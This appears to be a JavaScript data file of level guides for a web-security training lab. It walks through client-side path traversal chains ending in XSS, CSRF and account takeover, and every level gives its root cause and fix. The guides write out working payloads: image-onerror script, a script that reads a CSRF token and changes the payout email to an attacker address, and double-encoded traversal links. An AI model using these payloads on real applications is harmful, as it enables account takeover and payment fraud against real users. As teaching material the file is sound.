// Guides for the Ledger intro levels. Plain text; backticks mark inline code.
const PAYOUT_PAYLOAD = '<img src=x onerror="fetch(\'/ledger/api/account\').then(r=>r.json()).then(a=>fetch(\'/ledger/api/account/payout\',{method:\'POST\',headers:{\'Content-Type\':\'application/json\',\'X-CSRF-Token\':a.csrf},body:JSON.stringify({email:\'attacker@evil.invalid\'})}))">';
const ALERT_PAYLOAD = '<img src=x onerror=alert(document.domain)>';
const VICTIM = 'In Ledger you play both sides: plant content as mallory in the vendor portal (/vendor), then act as the victim by signing in as alice and opening the link you built, as if she clicked it in an email.';

export const LEDGER_GUIDES = {
  ledger1: {
    title: 'Level 1 · Read CSPT → payment fraud',
    path: '/level1',
    objective: 'Make alice\'s invoice viewer show your bank details as the payee, without any script.',
    gecko: 'Gecko finds this one: probe with `/level1?invoice=gecko-canary` and it maps the `invoice` query value to `/ledger/api/invoices/gecko-canary`. It will not flag your traversal payload, because the browser resolves `../` before sending.',
    hints: [
      'Open an invoice and watch the inspector: which part of the URL becomes part of the request path?',
      'Read the shipped bundle and its source map. One vendor endpoint shares the invoice schema, and you control its fields in the vendor portal.',
      'Set your IBAN in the vendor portal, then point `invoice` at `../vendors/mallory/payment`.',
    ],
    walkthrough: {
      steps: [
        'Source: the `invoice` query value. Sink: the viewer builds `/ledger/api/invoices/${invoice}` and renders the JSON fields as text. Open `/level1?invoice=1001` and confirm both in the inspector.',
        'Recon: `bundle.js.map` lists `/ledger/api/vendors/${handle}/payment` and notes it uses the same schema as an invoice. You control mallory\'s payment record.',
        'Plant: in the vendor portal (you are mallory), set "Pay to" to an IBAN you own and save.',
        'Traverse: as alice, open `/level1?invoice=../vendors/mallory/payment`. The browser resolves the request to `/ledger/api/vendors/mallory/payment`, and the viewer renders mallory\'s record as an invoice: alice sees your bank details.',
        'The inspector shows each hop, and the server marks the chain complete.',
      ],
      payload: '/level1?invoice=../vendors/mallory/payment',
      rootCause: 'The viewer trusts that any JSON returned from its path is an invoice. A read-only CSPT still changes what the victim sees and acts on.',
      fix: 'Validate the ID (numeric), encode the path segment, and check the response belongs to the requested invoice.',
    },
  },
  ledger2: {
    title: 'Level 2 · CSPT → planted HTML → XSS',
    path: '/level2',
    objective: 'Run script in Ledger\'s origin in alice\'s browser. Prove it with `alert(document.domain)`.',
    gecko: 'Gecko finds the `invoice` source (probe with a canary). The appended `/notes` suffix does not affect detection.',
    hints: [
      'The notes panel inserts its response with innerHTML. Which endpoint returns HTML you write?',
      'Your vendor bio is HTML at `/ledger/api/vendors/mallory/bio`. Traversing there gives `/ledger/api/vendors/mallory/bio/notes`, a 404. How do you drop a suffix the app appends?',
      'End your value with `?` so `/notes` becomes the query string, and URL-encode the value in the link.',
    ],
    walkthrough: {
      steps: [
        'Sink: the notes panel fetches `/ledger/api/invoices/${invoice}/notes` and assigns the response to innerHTML.',
        `Plant: in the vendor portal set your bio to \`${ALERT_PAYLOAD}\`. A \`<script>\` tag would not run through innerHTML; an error handler does.`,
        'Traverse: `../vendors/mallory/bio` alone produces `/ledger/api/vendors/mallory/bio/notes` (404). Add `?` so the appended `/notes` turns into a query string.',
        'As alice, open `/level2?invoice=..%2Fvendors%2Fmallory%2Fbio%3F` (the value URL-encoded once for the link). The bio is inserted, the image fails, `alert(document.domain)` runs, and the lab records it.',
      ],
      payload: `Bio: ${ALERT_PAYLOAD}\nLink: /level2?invoice=..%2Fvendors%2Fmallory%2Fbio%3F`,
      rootCause: 'A traversable fetch path feeds an innerHTML sink, and users can store HTML elsewhere on the same API.',
      fix: 'Render notes as text (or sanitize server-side), validate the ID, and encode path segments.',
    },
  },
  ledger3: {
    title: 'Level 3 · CSPT → XSS → account takeover',
    path: '/level3',
    objective: 'Turn the Level 2 chain into an account takeover: change alice\'s payout email to `attacker@evil.invalid`.',
    gecko: 'Gecko reads path segments too: `/level3/invoices/gecko-canary` maps to `/ledger/api/invoices/gecko-canary/notes`.',
    hints: [
      'The source moved into the path: `/level3/invoices/<id>`. The app decodes that segment before building the request.',
      'Find the payout endpoint in the bundle. It needs a CSRF token; where can script in the page read one?',
      '`GET /ledger/api/account` returns `csrf`. Your bio payload should fetch it, then POST the new payout email with `X-CSRF-Token`.',
    ],
    walkthrough: {
      steps: [
        'Recon: `bundle.js.map` shows `POST /ledger/api/account/payout` with `X-CSRF-Token`, and `GET /ledger/api/account` returns the token.',
        'Plant: write a bio that chains both requests. It runs in Ledger\'s origin with alice\'s cookies, so HttpOnly and SameSite do not matter, and it can read the token like the app does.',
        'Traverse from the path source: `/level3/invoices/..%2Fvendors%2Fmallory%2Fbio%3F`. The router decodes the segment to `../vendors/mallory/bio?`.',
        'As alice, open the link. The inspector shows the payload\'s two requests and the effect: payout email changed.',
      ],
      payload: `Bio: ${PAYOUT_PAYLOAD}\nLink: /level3/invoices/..%2Fvendors%2Fmallory%2Fbio%3F`,
      rootCause: 'Same-origin script can do anything the user can; CSRF tokens readable by the page do not stop it.',
      fix: 'Remove the HTML sink and require re-authentication for payout changes.',
    },
  },
  ledger4: {
    title: 'Level 4 · CSPT2CSRF',
    path: '/level4',
    objective: 'Change alice\'s recovery email to `attacker@evil.invalid` with one link, and no script.',
    gecko: 'Gecko finds the `approve` source with a canary: `/level4?approve=gecko-canary` → `POST /ledger/api/invoices/gecko-canary/approve`.',
    hints: [
      'The approve link sends a POST as soon as the page opens, with alice\'s CSRF token attached by the app. You control part of its path.',
      'Read the account section of the source map: an old mobile app still sends the recovery email on the query string.',
      'Point `approve` at `../account/recovery?email=attacker@evil.invalid&x=`; `&x=` swallows the appended `/approve`.',
    ],
    walkthrough: {
      steps: [
        'Source and sink: `approve` → `POST /ledger/api/invoices/${approve}/approve`, sent by the app with alice\'s session and her `X-CSRF-Token`.',
        'Recon: the source map notes that `/ledger/api/account/recovery` also accepts `?email=` for the old mobile app.',
        'Traverse the POST onto that endpoint, putting your email in the query string. `&x=` absorbs the `/approve` suffix.',
        'As alice, open the link. The request is a legitimate, token-carrying POST from her own browser: CSRF protection does not apply.',
      ],
      payload: '/level4?approve=..%2Faccount%2Frecovery%3Femail%3Dattacker%40evil.invalid%26x%3D',
      rootCause: 'A state-changing request with an input-controlled path, plus an endpoint that reads parameters from the query.',
      fix: 'Validate and encode the ID; accept parameters only from the JSON body; require re-authentication for recovery changes.',
    },
  },
  ledger5: {
    title: 'Level 5 · CSPT → open redirect → XSS',
    path: '/level5',
    objective: 'Run `alert(document.domain)` in Ledger\'s origin. The bio is sanitized now, and notes only load from `/ledger/api/`.',
    gecko: 'Gecko finds the `invoice` source. The redirect hop is invisible to it: it only compares the URL the app requested.',
    hints: [
      'If you cannot store HTML on Ledger, can Ledger fetch HTML from somewhere you control?',
      '`fetch()` follows redirects. The source map lists a legacy SSO bounce under `/ledger/api/`.',
      'Put `alert(document.domain)` in your status page, and point `invoice` at `../sso/return?next=http://localhost:57464/status/mallory&x=`.',
    ],
    walkthrough: {
      steps: [
        'Defense: the loader resolves the URL and rejects anything outside `/ledger/api/`, and bios are escaped.',
        'Gadget: `/ledger/api/sso/return?next=` redirects anywhere and lives under `/ledger/api/`, so it passes the check.',
        `Plant: in the vendor portal set your status page to \`${ALERT_PAYLOAD}\`. It is served from the sibling host with \`Access-Control-Allow-Origin: *\`, so the cross-origin fetch can read it.`,
        'As alice, open the link. The inspector (requests view) shows the redirect to the sibling host; the response lands in innerHTML and runs.',
      ],
      payload: `Status page: ${ALERT_PAYLOAD}\nLink: /level5?invoice=..%2Fsso%2Freturn%3Fnext%3Dhttp%3A%2F%2Flocalhost%3A57464%2Fstatus%2Fmallory%26x%3D`,
      rootCause: 'A path check on the first URL says nothing about where fetch ends up after a redirect.',
      fix: 'Fetch with `redirect: \'error\'` (or check `response.url`), allowlist redirect targets, and never render fetched HTML.',
    },
  },
  ledger6: {
    title: 'Level 6 · Encoding mismatch → XSS',
    path: '/level6',
    objective: 'Run `alert(document.domain)` despite the new filter: no `..`, and the resolved path must stay under `/ledger/api/invoices/`.',
    gecko: 'Gecko still finds the source; it also tries decoded and encoded variants of query values when matching.',
    hints: [
      'The filter looks for literal `..`. What other spellings of a dot does a URL parser accept?',
      'The browser does not treat `%2F` as a path separator, so the resolved path stays under `/ledger/api/invoices/`. The server decodes once before routing.',
      'Use `%2e%2e%2Fvendors%2Fmallory%2Fbio?` as the invoice value (URL-encode it again for the link). Your bio still holds the alert.',
    ],
    walkthrough: {
      steps: [
        'The client checks the raw string for `..` and the browser-resolved path for the prefix. Both checks see your encoded value as one harmless segment.',
        'The server decodes the path once, which turns `%2e%2e%2F` into `../`, and then resolves it: the request lands on `/ledger/api/vendors/mallory/bio`.',
        `Plant the alert bio again (\`${ALERT_PAYLOAD}\`) and open the link as alice.`,
      ],
      payload: `Bio: ${ALERT_PAYLOAD}\nLink: /level6?invoice=%252e%252e%252Fvendors%252Fmallory%252Fbio%3F`,
      rootCause: 'The client validates one representation; the server routes another.',
      fix: 'Validate IDs against an allowlist and reject encoded separators on the server.',
    },
  },
  ledger7: {
    title: 'Level 7 · Edge block → double decoding → CSPT2CSRF',
    path: '/level7',
    objective: 'Through the edge at `http://localhost:57465`, set alice\'s recovery email with the support-only override.',
    gecko: 'Gecko finds the `ack` source. The edge and origin decoding is beyond what it models.',
    hints: [
      'The source map lists a support tool under `/ledger/api/internal/`. Request it through the edge: what happens?',
      'The edge decodes once and blocks `/ledger/api/internal/`. The origin decodes once more, and then treats `%2e%2e` as `..`.',
      'From the `ack` POST, traverse with `%252e%252e/internal/recovery-override?email=attacker@evil.invalid&x=`.',
    ],
    walkthrough: {
      steps: [
        'Open Ledger at `http://localhost:57465/level7`; the support tool `/ledger/api/internal/recovery-override?email=` answers 403 from the edge, and 403 from the origin when you skip the edge.',
        'The notification link sends `POST /ledger/api/notifications/${ack}/ack` with alice\'s session.',
        '`%252e%252e` survives the browser (it is not a dot segment) and the edge (one decode gives `%2e%2e`, which is not a blocked path). The origin decodes once more and resolves `%2e%2e` as `..`.',
        'As alice, open the link through the edge. The POST lands on the override with your email in the query.',
      ],
      payload: 'http://localhost:57465/level7?ack=%25252e%25252e%2Finternal%2Frecovery-override%3Femail%3Dattacker%40evil.invalid%26x%3D',
      rootCause: 'The edge and the origin decode a different number of times, and the endpoint relies on the edge for access control.',
      fix: 'Decode once, canonically, at every layer; authorize the endpoint itself instead of relying on a path block.',
    },
  },
  ledger8: {
    title: 'Level 8 · Cookie tossing → cookie-sourced CSPT → ATO',
    path: '/level8',
    objective: 'Take over alice\'s payout email. This time there is no link into Ledger: she only opens your status page.',
    gecko: 'Gecko misses this one: the source is a cookie, not the URL. You find it by reading the client code or the Application tab.',
    hints: [
      'Which value does the dashboard build its widget request from? Look in DevTools → Application → Cookies.',
      'Your status page runs on `localhost:57464`. Cookies are scoped to the host, not the port.',
      'Status page: set `ledger_widget=../vendors/mallory/bio?` for `Path=/`, then send alice to `http://localhost:57463/level8`. Keep the Level 3 payout payload in your bio.',
    ],
    walkthrough: {
      steps: [
        'Source: the `ledger_widget` cookie; the dashboard fetches `/ledger/api/widgets/${cookie}` into innerHTML.',
        'Pages on another port of the same host can set cookies Ledger receives. Your status page on `localhost:57464` is one.',
        'Status page HTML: set the cookie, then navigate alice to the dashboard. Bio: the payout payload from Level 3.',
        'As alice, open `http://localhost:57464/status/mallory`. The dashboard loads your bio as its widget and the payload changes her payout email.',
      ],
      payload: `Status page: <script>document.cookie = 'ledger_widget=../vendors/mallory/bio?; Path=/'; location = 'http://localhost:57463/level8';</script>\nBio: ${PAYOUT_PAYLOAD}`,
      rootCause: 'A cookie is a CSPT source, and any page on the same host (any port) or a sibling subdomain can set it.',
      fix: 'Allowlist the widget name and encode it, and keep user-authored pages off Ledger\'s host.',
    },
  },
  ledger9: {
    title: 'Level 9 · Second-order CSPT → CSPT2CSRF',
    path: '/level9',
    objective: 'Change alice\'s recovery email when she simply opens your invoice.',
    gecko: 'Gecko misses this one: the path comes from data the API returns (your stored slug), never from the URL.',
    hints: [
      'Open invoice 1002 (yours) as alice and watch which request uses a value you control.',
      'The vendor "seen" POST is built from your storefront slug, which the vendor portal stores as-is.',
      'Set your slug to `../account/recovery?email=attacker@evil.invalid&x=`.',
    ],
    walkthrough: {
      steps: [
        'Second-order source: `invoice.vendorSlug`, returned by the API and set by you in the vendor portal. Developers often treat their own API\'s data as trusted and skip encoding.',
        'Sink: opening an invoice sends `POST /ledger/api/vendors/${vendorSlug}/seen` with alice\'s CSRF token.',
        'Plant the slug, then as alice open `/level9?invoice=1002`. The POST lands on the recovery endpoint, whose query fallback takes your email.',
      ],
      payload: 'Slug: ../account/recovery?email=attacker@evil.invalid&x=\nLink: /level9?invoice=1002',
      rootCause: 'Data from your own API is still attacker-controlled when users write it; concatenating it into a path is a CSPT.',
      fix: 'Encode every path segment regardless of where the value came from, validate slugs on write, and drop the query fallback.',
    },
  },
  ledger10: {
    title: 'Level 10 · Patched release',
    path: '/level10',
    objective: 'Replay the chains from Levels 1–9 against this release and confirm each one stops. For each, name the fix that breaks it.',
    gecko: 'Gecko still reports the deep-link sources here: a source alone is not a vulnerability. What matters is whether the value can still change the request path.',
    hints: [
      'Every level\'s first hop is still worth trying. Watch where each one fails.',
      'Which fixes are on the client (validation, encoding, textContent) and which on the server (no query fallback, redirect allowlist, encoded-separator rejection, sanitizer)?',
      'If one fix regressed, which chains would reopen? That is how you prioritize a report.',
    ],
    walkthrough: {
      steps: [
        'Invoice, approve and ack IDs must be numeric and are encoded, so traversal never leaves the browser.',
        'Notes and widgets render as text, and bios are escaped, so HTML gadgets are inert.',
        'The SSO bounce accepts only Ledger paths, the recovery endpoint ignores the query string, and the support override needs a support role.',
        'The server rejects encoded separators, and second-order slugs are encoded before use.',
        'When you have replayed each chain, use "Mark defense confirmed".',
      ],
      payload: '(none: this release is the fixed baseline)',
      rootCause: 'Every chain needed several weaknesses at once; each fix removes at least one hop.',
      fix: 'Defense in depth: validate and encode every path input, render text, remove query fallbacks, allowlist redirects, and decode canonically.',
    },
  },
};
